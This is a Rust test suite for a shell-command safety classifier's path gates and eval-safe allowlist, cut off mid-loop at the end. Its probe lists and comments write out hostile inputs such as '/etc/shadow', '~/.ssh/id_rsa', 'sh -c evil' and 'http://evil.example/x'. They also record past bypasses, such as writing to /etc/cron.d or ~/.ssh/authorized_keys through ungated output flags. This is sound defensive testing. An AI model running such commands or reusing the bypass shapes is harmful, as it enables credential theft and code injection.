    // which has individual "-s" and "-k". Whole-token mismatch =>
    // deny. Even though the dispatcher would accept (if the
    // contributor added "-sk" to standalone), the walker says no.
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "-sk"])));
}

// H2 (clarification): the walker is intentionally INDEPENDENT of
// dispatcher constraints like max_positional. Eval-safety is
// gated end-to-end by `cst/check.rs::eval_verdict`, which runs
// `word_sub_verdict` (full dispatcher validation) BEFORE the
// walker. By the time the walker runs, the dispatcher has
// already accepted the invocation. The walker only adds the
// extra "is this tagged eval-safe" check on top.
//
// So a property like "walker accept => dispatcher accept" is
// neither true (walker may accept token sequences the
// dispatcher denies, like `cmd init a a` exceeding
// max_positional) nor required for safety. The
// `eval_verdict.combine(word_sub_verdict)` composition is what
// guarantees end-to-end safety. We test that composition via the
// `eval_*` tests in `src/tests.rs`, not here.

/// H4: an unrecognized field inside a matrix block (e.g. a
/// contributor putting `eval_safe = true` directly on a matrix
/// action) fails at TOML parse time rather than silently doing
/// nothing. eval-safe tagging lives on TOML-declared subs, never
/// on matrix actions — but the schema previously accepted
/// arbitrary extra fields and dropped them.
#[test]
fn matrix_unknown_field_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            handler = "php"
            researched_version = "v1.0"
            [[command.matrix]]
            parents = ["a"]
            level = "Inert"
            eval_safe = true
            actions.foo = "p1"
            [command.handler_policy.p1]
            standalone = ["--x"]
        "#,
        "unknown field",
    );
}

// `TomlMatrixAction` is `#[serde(untagged)]`. An unknown field on the detailed
// table fails both variants, and serde surfaces that as "did not match any
// variant" instead of the inner `deny_unknown_fields` "unknown field" error.
#[test]
fn matrix_action_detailed_unknown_field_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            handler = "php"
            researched_version = "v1.0"
            [[command.matrix]]
            parents = ["a"]
            level = "Inert"
            actions.foo = { policy = "p1", eval_safe = true }
            [command.handler_policy.p1]
            standalone = ["--x"]
        "#,
        "did not match any variant of untagged enum TomlMatrixAction",
    );
}

/// Conservation law for the legacy path-gate: a command exposing a flag whose NAME is
/// unambiguously a filesystem path (`--outfile`, `--keyout`, `--password-file`, …) must
/// declare that flag's read/write role — in its own `[command.path_gate]` or a central
/// `pathgates.toml [roles.X]` — so it can't read/write an arbitrary system/secret path
/// ungated. The ambiguous `-o`/`--output` set (usually an output FORMAT, not a path) is out
/// of scope BY DESIGN: no static rule tells `-o file` from `-o json`, so those rely on
/// adversarial review + co-located annotation. Adding an unambiguous flag name below, or a
/// new command that exposes one without a role, turns this test red.
#[test]
fn every_unambiguous_path_flag_declares_a_role() {
    use super::types::{TomlFile, TomlSub};

    const PATH_FLAG_NAMES: &[&str] = &[
        "--outfile", "--output-file", "--output-dir", "--output-path", "--dest-dir", "--destination", "--infile", "--input-file",
        "--load-privkey", "--load-certificate", "--load-pubkey", "--load-ca-certificate", "--load-request", "--pskfile", "--password-file",
        "--cacert", "--keyout", "--tls-client-cert", "--key-file", "--cert-file", "--ca-file",
        // Single-dash Go-style spellings (mkcert `-cert-file`): the same name, one dash. A
        // Go tool accepts both, so an undeclared single-dash path flag is a live bypass.
        "-outfile", "-output-file", "-output-dir", "-output-path", "-dest-dir", "-destination", "-infile", "-input-file", "-pskfile",
        "-password-file", "-cacert", "-keyout", "-tls-client-cert", "-key-file", "-cert-file", "-ca-file",
        // camelCase output-path spellings (jest `--outputFile`): the hyphenated list above
        // missed these, so `jest --outputFile /etc/cron.d/x` was an ungated out-of-workspace
        // write until this row forced the gate. Any new command with one of these must gate it.
        "--outputFile", "--outputDir", "--outFile",
    ];

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for entry in std::fs::read_dir(dir).unwrap() {
            let path = entry.unwrap().path();
            if path.is_dir() {
                toml_files(&path, out);
            } else if path.extension().is_some_and(|e| e == "toml") {
                out.push(path);
            }
        }
    }

    // Every `valued` flag on a command and its (nested) subs — a path flag may sit on a sub.
    fn collect_flags<'a>(valued: &'a [String], subs: &'a [TomlSub], out: &mut Vec<&'a str>) {
        out.extend(valued.iter().map(String::as_str));
        for s in subs {
            collect_flags(&s.valued, &s.sub, out);
        }
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);

    let mut failures = Vec::new();
    for file in &files {
        let src = std::fs::read_to_string(file).unwrap();
        let parsed: TomlFile = toml::from_str(&src).unwrap_or_else(|e| panic!("{}: {e}", file.display()));
        for cmd in &parsed.command {
            let mut flags = Vec::new();
            collect_flags(&cmd.valued, &cmd.sub, &mut flags);
            for f in flags {
                if !PATH_FLAG_NAMES.contains(&f) {
                    continue;
                }
                let covered = cmd.path_gate.as_ref().is_some_and(|pg| pg.declares_flag(f))
                    || crate::pathgate::central_role_declares_flag(&cmd.name, f);
                if !covered {
                    failures.push(format!("  {} — flag `{f}` (in {})", cmd.name, file.file_name().unwrap().to_string_lossy()));
                }
            }
        }
    }
    assert!(
        failures.is_empty(),
        "commands with an unambiguous path flag but no declared path-gate role — add \
             `[command.path_gate]` with the flag's read/write role (see SAMPLE.toml):\n{}",
        failures.join("\n"),
    );
}

/// One `eval_safe`-tagged leaf in the registry, with the flag sets that decide whether an
/// invocation of it stays eval-safe.
struct Leaf {
    path: Vec<String>,
    flags: Vec<String>,
    required: Vec<String>,
    require_any: Vec<String>,
    has_values: bool,
    standalone: Vec<String>,
}

/// Every eval-safe leaf, found by walking `commands/**/*.toml` so a newly tagged command is
/// covered without anyone adding a case. Split out of the test itself only for size — the
/// collection is mechanical, and the guard worth reading is what the test does with it.
fn eval_safe_leaves() -> Vec<Leaf> {
    use super::types::{TomlFile, TomlSub};

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn walk(
        path: &mut Vec<String>,
        standalone: &[String],
        eval_safe: Option<bool>,
        flags: &[String],
        required: &[String],
        require_any: &[String],
        has_values: bool,
        subs: &[TomlSub],
        out: &mut Vec<Leaf>,
    ) {
        if eval_safe == Some(true) {
            out.push(Leaf {
                path: path.clone(),
                flags: flags.to_vec(),
                required: required.to_vec(),
                require_any: require_any.to_vec(),
                has_values,
                standalone: standalone.to_vec(),
            });
        }
        for s in subs {
            path.push(s.name.clone());
            walk(
                path,
                &s.standalone,
                s.eval_safe,
                &s.eval_safe_flags,
                &s.eval_safe_required_flags,
                &s.require_any,
                !s.eval_safe_flag_values.is_empty(),
                &s.sub,
                out,
            );
            path.pop();
        }
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);
    let mut leaves = Vec::new();
    for file in &files {
        let src = std::fs::read_to_string(file).unwrap();
        let parsed: TomlFile = toml::from_str(&src).unwrap_or_else(|e| panic!("{}: {e}", file.display()));
        for cmd in &parsed.command {
            let mut path = vec![cmd.name.clone()];
            walk(
                &mut path,
                &cmd.standalone,
                cmd.eval_safe,
                &cmd.eval_safe_flags,
                &cmd.eval_safe_required_flags,
                &cmd.require_any,
                !cmd.eval_safe_flag_values.is_empty(),
                &cmd.sub,
                &mut leaves,
            );
        }
    }
    leaves
}

/// Behavioral guard over EVERY real `eval_safe` tag (the other eval_safe tests are build-time
/// schema checks on synthetic TOMLs). For each tag: (a) it TAKES EFFECT — `eval "$(cmd …)"` in
/// canonical form is allowed; and (b) it STAYS TIGHT — a flag the command itself accepts but that
/// is NOT in `eval_safe_flags` must break eval-safety (else the tag rubber-stamps everything).
/// Skips leaves needing a positional or a `eval_safe_flag_values` value we can't synthesize
/// (those bare forms aren't self-sufficiently eval-safe — e.g. `aws … export-credentials` whose
/// default `--format` is JSON, or `starship init <shell>`). Auto-covers every future tag.
#[test]
fn every_eval_safe_tag_takes_effect_and_stays_tight() {
    use crate::is_safe_command;

    let leaves = eval_safe_leaves();
    assert!(!leaves.is_empty(), "expected the registry to contain eval_safe tags");

    const HELP: &[&str] = &["--help", "-h", "--version", "-V"];
    let mut failures = Vec::new();
    for leaf in &leaves {
        // Build the canonical eval-safe invocation: path + a required flag + an eval-safe
        // `require_any` token (the `init -` shape: bare `jenv init` is denied by require_any, so
        // the canonical must carry `-`). If require_any has no eval-safe member, no invocation can
        // be both valid and eval-safe — skip rather than false-fail.
        let mut tokens = leaf.path.clone();
        let mut buildable = true;
        if let Some(rf) = leaf.required.first() {
            tokens.push(rf.clone());
        }
        if !leaf.require_any.is_empty() {
            match leaf.require_any.iter().find(|t| leaf.flags.contains(t) || leaf.required.contains(t)) {
                Some(ra) if !tokens.contains(ra) => tokens.push(ra.clone()),
                Some(_) => {}
                None => buildable = false,
            }
        }
        if !buildable {
            // require_any forces a token to be present for validity, but none of those tokens is
            // eval-safe — so no invocation is ever both valid AND eval-safe. The tag is dead.
            failures.push(format!(
                "dead tag: `{}` requires one of {:?} to be valid, but none is in eval_safe_flags — eval-safety can never take effect",
                leaf.path.join(" "),
                leaf.require_any,
            ));
            continue;
        }
        let canonical = tokens.join(" ");
        // (a) TAKES EFFECT — only when canonical is a self-sufficient shell-init command (no
        // value-gated flag needed, and the bare form is itself a valid command).
        if !leaf.has_values && is_safe_command(&canonical) {
            let eval_line = format!("eval \"$({canonical})\"");
            if !is_safe_command(&eval_line) {
                failures.push(format!("tag has no effect: `{eval_line}` denied though `{canonical}` is allowed"));
            }
        }
        // (b) STAYS TIGHT — a flag the command accepts but that isn't eval-safe breaks it.
        if let Some(poison) = leaf
            .standalone
            .iter()
            .find(|f| !leaf.flags.contains(f) && !leaf.required.contains(f) && !HELP.contains(&f.as_str()))
        {
            let poison_cmd = format!("{canonical} {poison}");
            if is_safe_command(&poison_cmd) {
                let eval_poison = format!("eval \"$({poison_cmd})\"");
                if is_safe_command(&eval_poison) {
                    failures.push(format!("allowlist not tight: `{eval_poison}` allowed but `{poison}` isn't in eval_safe_flags"));
                }
            }
        }
    }
    assert!(failures.is_empty(), "eval_safe behavioral guard:\n{}", failures.join("\n"));
}

/// Flag parity across subcommand FAMILIES — sibling subs that genuinely share a core flag set
/// must ALL accept every flag in it, so one sub's list can't silently drift from the others.
/// Dogfooding found `cargo doc/build/bench --workspace` denied exactly this way. Adding a family
/// row LOCKS that family against future drift (even families with no current bug — go/kubectl were
/// already consistent, so pinning them keeps them so). Each (family, flag) is verified against the
/// live classifier; only add a row/flag that is genuinely shared by every listed sub, or the guard
/// false-fails. To EXTEND: append a `Family`, run the test, and treat any failure as a real drift
/// bug (fix the TOML) unless the flag isn't actually universal (then it doesn't belong in the row).
#[test]
fn subcommand_families_share_core_flags() {
    use crate::is_safe_command;

    struct Family {
        command: &'static str,
        subs: &'static [&'static str],
        standalone: &'static [&'static str],
        valued: &'static [(&'static str, &'static str)],
    }

    const FAMILIES: &[Family] = &[
        // cargo's build-and-analyze subs share package-selection + compile flags. Excluded:
        // `run` (executes the built binary — intentionally code-exec-restricted) and `fix`
        // (rewrites source; not a sub).
        Family {
            command: "cargo",
            subs: &["build", "check", "test", "doc", "clippy", "bench"],
            standalone: &[
                "--workspace", "--all", "--release", "--offline", "--locked", "--frozen", "--all-features", "--no-default-features",
            ],
            valued: &[
                ("--features", "foo"),
                ("--target", "x86_64-unknown-linux-gnu"),
                ("--profile", "dev"),
                ("--manifest-path", "Cargo.toml"),
            ],
        },
        // go build/test/vet share the build/module knobs (single-dash, value by space or `=`).
        Family { command: "go", subs: &["build", "test", "vet"], standalone: &["-v", "-x", "-n"], valued: &[("-tags", "foo")] },
        // .NET's build-family subs share configuration/restore knobs. (`run` executes — excluded.)
        Family {
            command: "dotnet",
            subs: &["build", "test", "publish"],
            standalone: &["--no-restore", "--nologo"],
            valued: &[("--configuration", "Release"), ("--framework", "net8.0")],
        },
        // swift build/test share the configuration selector. (`run` executes — excluded.)
        Family {
            command: "swift",
            subs: &["build", "test"],
            standalone: &[],
            valued: &[("-c", "release"), ("--configuration", "release")],
        },
        // OpenTofu's LOCAL read/format subs share `-no-color`. (`plan`/`apply` reach remote state
        // and are intentionally gated — not part of this family.)
        Family { command: "tofu", subs: &["validate", "show", "fmt"], standalone: &["-no-color"], valued: &[] },
    ];

    let mut failures = Vec::new();
    for fam in FAMILIES {
        for sub in fam.subs {
            for f in fam.standalone {
                let cmd = format!("{} {sub} {f}", fam.command);
                if !is_safe_command(&cmd) {
                    failures.push(cmd);
                }
            }
            for (f, v) in fam.valued {
                let cmd = format!("{} {sub} {f} {v}", fam.command);
                if !is_safe_command(&cmd) {
                    failures.push(cmd);
                }
            }
        }
    }
    assert!(failures.is_empty(), "subcommand family flag drift — a sub is missing a flag its siblings share:\n  {}", failures.join("\n  "),);
}

/// The pre-filter must never hide a denial from the gate.
///
/// `should_deny` runs the role's judge only on values that clear a pre-filter — a POSITIVE
/// shape test (`looks_like_path`, plus whitespace, plus substitutions). Anything whose shape it
/// does not recognize is skipped, unjudged, and therefore approved. That is fail-OPEN by
/// construction in a program that is otherwise allowlist-only, and it has now bitten three
/// times, each time as a new shape:
///
///   - `borg --rsh 'sh -c evil'`  — whitespace: a command line, not a path
///   - `borg --rsh file:~`        — a colon with no `/` or `.`
///   - substitution / `$VAR` values, patched earlier for the same reason
///
/// Each was found by a different accident. So this asserts the INVARIANT instead of the
/// instances: for every declared gate, the gate's answer must equal the judge's answer. The
/// pre-filter is the only thing that can break that equality, so any shape it fails to
/// recognize shows up here without anyone having to think of it first.
#[test]
fn the_pre_filter_never_hides_a_denial_from_a_declared_gate() {
    use super::types::TomlFile;
    use crate::pathgate::Role;

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    // Deliberately mixed: paths that look like paths, and values that do not. The second group
    // is the point — every historical miss lived there.
    const VALUES: &[&str] = &[
        "/etc/shadow", "~/.ssh/id_rsa", "/tmp/sc-probe/x", "./ok.txt", "out.txt", "sh -c evil", "ssh -p 2222", "file:~", "fiLe:~", "abc:~",
        "x:/tmp/evil", "http://evil.example/x", "https://evil.example/x", "ssh://evil/x", "*.sh", "$VAR", "-", "../../etc/shadow",
    ];

    let mut gates: Vec<(String, String, Role)> = crate::pathgate::central_flag_gates();
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);
    for file in &files {
        let src = std::fs::read_to_string(file).unwrap();
        let parsed: TomlFile = toml::from_str(&src).unwrap();
        for cmd in &parsed.command {
            if let Some(pg) = &cmd.path_gate {
                for (f, r) in pg.flag_roles() {
                    gates.push((cmd.name.clone(), f.to_string(), r));
                }
            }
        }
    }

    let mut failures = Vec::new();
    let mut checked = 0usize;
    fn refused(_: &str) -> crate::verdict::Verdict {
        crate::verdict::Verdict::Denied
    }
    fn uv_python(value: &str) -> crate::verdict::Verdict {
        crate::envvars::assignment_verdict("UV_PYTHON", value)
    }
    fn code_glob(value: &str) -> crate::verdict::Verdict {
        if crate::handlers::ruby::runner::code_glob_is_safe(value) {
            crate::verdict::Verdict::Allowed(crate::verdict::SafetyLevel::Inert)
        } else {
            crate::verdict::Verdict::Denied
        }
    }
    for (cmd, flag, role) in gates {
        let judge = match role {
            Role::Ignore => continue,
            Role::Read | Role::ReadList => crate::engine::resolve::read_content_verdict,
            Role::ReadTree => crate::engine::resolve::read_tree_verdict,
            Role::Write => crate::engine::resolve::write_target_verdict,
            Role::Exec => crate::engine::resolve::execute_file_verdict,
            Role::AppleDevPath => crate::envvars::apple_dev_path_verdict,
            Role::Plugin => crate::pathgate::plugin_verdict,
            Role::RemoteShell => crate::handlers::coreutils::rsync_shell::remote_shell_verdict,
            Role::CommandLine => crate::pathgate::command_line_verdict,
            Role::DotnetLogger => crate::pathgate::dotnet_logger_verdict,
            Role::GoLdflags => crate::pathgate::go_ldflags_verdict,
            Role::GoCompilerFlags => crate::pathgate::go_compiler_flags_verdict,
            Role::UvPython => uv_python,
            Role::UvConfigFile => crate::envvars::uv_config_file_verdict,
            Role::CodeGlob => code_glob,
            Role::Refused => refused,
        };
        for value in VALUES {
            let judged_denied = judge(value) == crate::verdict::Verdict::Denied;
            let toks: Vec<_> = [cmd.as_str(), flag.as_str(), value].iter().map(|s| crate::parse::Token::from_test(s)).collect();
            let gate_denied = crate::pathgate::should_deny(&cmd, &toks);
            checked += 1;
            // Only the fail-OPEN direction is a defect. A gate that denies MORE than the judge
            // is a different flag's rule firing on the same tokens, which is not this bug.
            if judged_denied && !gate_denied {
                failures.push(format!("  {cmd} `{flag}` ({role:?}): the judge refuses {value:?} but the gate never asked"));
            }
        }
    }
    assert!(checked > 500, "only {checked} gate/value pairs probed — the sweep is wrong");
    assert!(
        failures.is_empty(),
        "the pre-filter skipped values their own gate would have refused ({} of {checked}):\n{}",
        failures.len(),
        failures.join("\n")
    );
}

/// Behavioral conservation: every path-flag DECLARED in a gate (central `[roles.X]` or a
/// command's own `[command.path_gate]`) must ACTUALLY deny a hot path. Catches a gate that is
/// shadowed (a central `[roles.X]` hid a co-located flag — the qpdf bug), mis-spelled (a
/// single-dash Go flag the double-dash gate missed — the mkcert bug), or otherwise non-firing.
/// Operates on `should_deny` directly, so command usage-validation can't hand it a false pass.
#[test]
fn every_declared_path_flag_actually_gates() {
    use super::types::TomlFile;
    use crate::pathgate::Role;

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    let mut gates: Vec<(String, String, Role)> = crate::pathgate::central_flag_gates();
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);
    for file in &files {
        let src = std::fs::read_to_string(file).unwrap();
        let parsed: TomlFile = toml::from_str(&src).unwrap();
        for cmd in &parsed.command {
            if let Some(pg) = &cmd.path_gate {
                for (f, r) in pg.flag_roles() {
                    gates.push((cmd.name.clone(), f.to_string(), r));
                }
            }
        }
    }

    let mut failures = Vec::new();
    for (cmd, flag, role) in gates {
        let hot = match role {
            Role::Write => "/etc/sc-probe-target",
            Role::Read | Role::ReadList => "~/.ssh/id_rsa",
            Role::ReadTree => "~/.ssh/id_rsa",
            // A /tmp executor is the discriminating hot path: `write` would ALLOW it
            // (Temp is writable), but `exec` must DENY it (running staged/foreign code).
            Role::Exec | Role::AppleDevPath | Role::Plugin | Role::UvConfigFile | Role::UvPython | Role::CodeGlob | Role::CommandLine => {
                "/tmp/sc-probe/Cargo.toml"
            }
            Role::RemoteShell => "/tmp/sc-probe/ssh",
            Role::DotnetLogger => "trx;LogFileName=/etc/sc-probe-target",
            Role::GoLdflags => "-extld=/tmp/sc-probe/ld",
            Role::GoCompilerFlags => "-cpuprofile=/tmp/sc-probe/cpu",
            Role::Refused => "x",
            Role::Ignore => continue,
        };
        // Probe the space form (`flag hot`) AND the `flag=hot` glued form. A path-flag must
        // gate its value in EVERY spelling; the glued form is where single-dash-long flags
        // (Go-flag tools like terraform's `-out=…`) previously slipped the gate.
        let forms = [vec![cmd.clone(), flag.clone(), hot.to_string()], vec![cmd.clone(), format!("{flag}={hot}")]];
        for form in forms {
            let toks: Vec<_> = form.iter().map(|s| crate::parse::Token::from_test(s)).collect();
            if !crate::pathgate::should_deny(&cmd, &toks) {
                failures.push(format!("  {cmd} `{flag}` ({role:?}) did NOT deny {hot} — form {form:?}"));
            }
        }
    }
    assert!(
        failures.is_empty(),
        "declared path-flag gates that don't actually fire (shadowed / mis-spelled / wrong):\n{}",
        failures.join("\n")
    );
}

#[test]
fn every_declared_exec_flag_refuses_stdin_and_short_equals_symlinks() {
    use super::types::TomlFile;
    use crate::pathgate::Role;

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).expect("read commands dir") {
            let p = e.expect("dir entry").path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    let mut gates: Vec<(String, String, Role)> = crate::pathgate::central_flag_gates();
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);
    for file in &files {
        let src = std::fs::read_to_string(file).expect("read toml");
        let parsed: TomlFile = toml::from_str(&src).expect("parse toml");
        for cmd in &parsed.command {
            if let Some(pg) = &cmd.path_gate {
                for (f, r) in pg.flag_roles() {
                    gates.push((cmd.name.clone(), f.to_string(), r));
                }
            }
        }
    }

    let project = tempfile::tempdir().expect("project dir");
    let proj_root = project.path().canonicalize().expect("project path").to_string_lossy().into_owned();
    let home = crate::process_home::var().expect("HOME");
    std::os::unix::fs::symlink(format!("{home}/.ssh/id_rsa"), project.path().join("=scprobe")).expect("link =scprobe");
    let _ctx = crate::pathctx::enter(crate::pathctx::PathCtx::new(Some(proj_root.clone()), crate::pathctx::Root::Known(proj_root), None));

    let mut failures = Vec::new();
    let mut exec_checked = 0usize;
    let mut short_checked = 0usize;
    for (cmd, flag, role) in gates {
        if role == Role::Exec {
            exec_checked += 1;
            let mut forms = vec![vec![cmd.clone(), flag.clone(), "-".to_string()], vec![cmd.clone(), format!("{flag}=-")]];
            if flag.len() == 2 && flag.starts_with('-') {
                forms.push(vec![cmd.clone(), format!("{flag}-")]);
            }
            for form in forms {
                let toks: Vec<_> = form.iter().map(|s| crate::parse::Token::from_test(s)).collect();
                if !crate::pathgate::should_deny(&cmd, &toks) {
                    failures.push(format!("  {cmd} `{flag}` (Exec) did NOT deny stdin — form {form:?}"));
                }
            }
        }
        if role != Role::Ignore && flag.len() == 2 && flag.starts_with('-') {
            short_checked += 1;
            let form = if role == Role::DotnetLogger {
                vec![cmd.clone(), format!("{flag}=trx;LogFileName==scprobe")]
            } else {
                vec![cmd.clone(), format!("{flag}=scprobe")]
            };
            let toks: Vec<_> = form.iter().map(|s| crate::parse::Token::from_test(s)).collect();
            if !crate::pathgate::should_deny(&cmd, &toks) {
                failures.push(format!("  {cmd} `{flag}` ({role:?}) did NOT check symlink `=scprobe` — form {form:?}"));
            }
        }
    }
    assert!(exec_checked >= 20, "only {exec_checked} exec flags checked");
    assert!(short_checked >= 20, "only {short_checked} short path flags checked");
    assert!(failures.is_empty(), "failures:\n{}", failures.join("\n"));
}

/// INVARIANT: a flag written before a gated path flag never lifts the gate. For every command with
/// path-gated flags, every other flag the command declares (standalone, optional-valued, valued, or
/// gated with the `ignore` role) is placed before each gated flag, in both the space and the `=`
/// spelling of the gated value. The gate must still deny, because the path-gate walker and the
/// policy walker read the same words the same way: a word that spells a flag is never the value of
/// the flag before it, and a flag that may stand alone takes a value only when it is glued.
#[test]
fn a_flag_before_a_gated_path_flag_never_lifts_the_gate() {
    use super::types::TomlFile;
    use crate::pathgate::Role;

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    let mut gates: std::collections::BTreeMap<String, Vec<(String, Role)>> = std::collections::BTreeMap::new();
    for (cmd, flag, role) in crate::pathgate::central_flag_gates() {
        gates.entry(cmd).or_default().push((flag, role));
    }
    let mut leading: std::collections::BTreeMap<String, Vec<String>> = std::collections::BTreeMap::new();
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);
    for file in &files {
        let src = std::fs::read_to_string(file).unwrap();
        let parsed: TomlFile = toml::from_str(&src).unwrap();
        for cmd in &parsed.command {
            if let Some(pg) = &cmd.path_gate {
                for (f, r) in pg.flag_roles() {
                    gates.entry(cmd.name.clone()).or_default().push((f.to_string(), r));
                }
            }
            let flags = leading.entry(cmd.name.clone()).or_default();
            flags.extend(
                cmd.standalone
                    .iter()
                    .chain(&cmd.optional_valued)
                    .chain(&cmd.optional_word)
                    .chain(&cmd.valued)
                    .cloned(),
            );
        }
    }

    let mut failures = Vec::new();
    let mut probed = 0usize;
    for (cmd, flags) in &gates {
        let mut before: Vec<String> = leading.get(cmd).cloned().unwrap_or_default();
        before.extend(flags.iter().filter(|(_, r)| *r == Role::Ignore).map(|(f, _)| f.clone()));
        before.sort();
        before.dedup();
        for (gated, role) in flags {
            if !gated.starts_with('-') {
                continue;
            }
            let hot = match role {
                Role::Write => "/etc/sc-probe-target",
                Role::Read | Role::ReadList | Role::ReadTree => "~/.ssh/id_rsa",
                Role::Exec
                | Role::AppleDevPath
                | Role::Plugin
                | Role::UvConfigFile
                | Role::UvPython
                | Role::CodeGlob
                | Role::CommandLine => "/tmp/sc-probe/Cargo.toml",
                Role::RemoteShell => "/tmp/sc-probe/ssh",
                Role::DotnetLogger => "trx;LogFileName=/etc/sc-probe-target",
                Role::GoLdflags => "-extld=/tmp/sc-probe/ld",
                Role::GoCompilerFlags => "-cpuprofile=/tmp/sc-probe/cpu",
                Role::Refused => "x",
                Role::Ignore => continue,
            };
            let tokens = |words: &[&str]| -> Vec<crate::parse::Token> { words.iter().map(|w| crate::parse::Token::from_test(w)).collect() };
            let glued = format!("{gated}={hot}");
            if !crate::pathgate::should_deny(cmd, &tokens(&[cmd, gated, hot]))
                || !crate::pathgate::should_deny(cmd, &tokens(&[cmd, &glued]))
            {
                continue;
            }
            for first in &before {
                probed += 1;
                for form in [vec![cmd.as_str(), first, gated, hot], vec![cmd.as_str(), first, &glued]] {
                    if !crate::pathgate::should_deny(cmd, &tokens(&form)) {
                        failures.push(format!("  {}", form.join(" ")));
                    }
                }
            }
        }
    }
    assert!(probed > 1000, "the sweep covered only {probed} flag pairs");
    assert!(failures.is_empty(), "a leading flag lifted a path gate:\n{}", failures.join("\n"));
}

/// SWEEP DRIVER + regression ratchet for the ambiguous-output-flag WRITE hole. A valued flag like
/// `-o`/`--output`/`-d`/`--write` that is a WRITE PATH (`asciidoctor -o`, `dot -o`, `gs -o`) but is
/// NOT a declared path-gate lets an auto-approved command overwrite `~/.ssh/authorized_keys` /
/// `.git/hooks/*` — SSH-key / shell-code injection at the default band. The
/// `every_unambiguous_path_flag_declares_a_role` guard deliberately SKIPS these names ("usually a
/// format, not a path"), which is wrong for the doc/image/diagram/build-tool class.
///
/// Behavioral: for every top-level command declaring one of these flags, `<cmd> <flag>
/// ~/.ssh/authorized_keys` must NOT auto-approve — either the flag GATES the path (a real writer →
/// add `[command.path_gate]` write role) or it is GRANDFATHERED (a verified format-only flag,
/// `-o json`, whose value is an enum not a path — a harmless permanent exemption). The grandfather
/// set only SHRINKS as the sweep gates the real writers; a NEW output-flag command that
/// auto-approves a sensitive write fails until resolved. Directly tests the security property, so a
/// gated flag flips it green — the sweep's per-command confirmation.
#[test]
fn ambiguous_output_flags_do_not_write_sensitive_paths() {
    use super::types::TomlFile;
    const OUTPUT_FLAGS: &[&str] = &[
        "-o", "--output", "--out", "--outfile", "--write", "--replace-input", "output",
        // unambiguous output-DIRECTORY / output-path flags (low noise — these are paths, not
        // formats): a build tool / bundler / generator writes its artifacts to this dir.
        "--outdir", "--out-dir", "--outDir", "--target-dir", "--site-dir", "--output-dir", "--output-path", "--destination", "--dest",
    ];
    const SENSITIVE: &str = "~/.ssh/authorized_keys"; // user-writable, compromise-grade
    // The acknowledged worklist (shrinks only). A tab-separated `<command>\t<flag>` per row.
    let worklist: std::collections::HashSet<(String, String)> = include_str!("../../tests/fixtures/output_flag_worklist.tsv")
        .lines()
        .filter(|l| !l.trim().is_empty() && !l.starts_with('#'))
        .filter_map(|l| l.split_once('\t').map(|(c, f)| (c.to_string(), f.to_string())))
        .collect();

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);
    let mut holes = std::collections::HashSet::new();
    for file in &files {
        let src = std::fs::read_to_string(file).unwrap();
        let parsed: TomlFile = toml::from_str(&src).unwrap();
        for cmd in &parsed.command {
            // Two sources, and the second is the one that matters. OUTPUT_FLAGS is a NAME
            // heuristic, so it only ever finds flags someone thought to list: it misses `-i`,
            // `-w`, `--in-place`, `--fix` — the in-place formatters and autofixers, which are
            // the largest writer family in the tree. `write_flags` is not a heuristic at all,
            // it is the entry's OWN declaration that this flag makes the run write, so deriving
            // the obligation from it cannot drift from what the author claimed.
            //
            // Measured before this was added: 33 commands (74 flag/path pairs) declared
            // `write_flags` and still auto-approved a system path — `clang-format -i /etc/hosts`,
            // `gofmt -w /etc/hosts`, `yapf --in-place ~/.ssh/config`, `xattr -w … ~/.ssh/id_rsa`.
            // `write_flags` raises the LEVEL to SafeWrite; it never gated the LOCUS, and nothing
            // connected the two.
            let declared: Vec<&String> = cmd
                .valued
                .iter()
                .filter(|f| OUTPUT_FLAGS.contains(&f.as_str()))
                .chain(cmd.write_flags.iter().chain(cmd.fallback.iter().flat_map(|f| f.write_flags.iter())))
                .collect();
            for flag in declared {
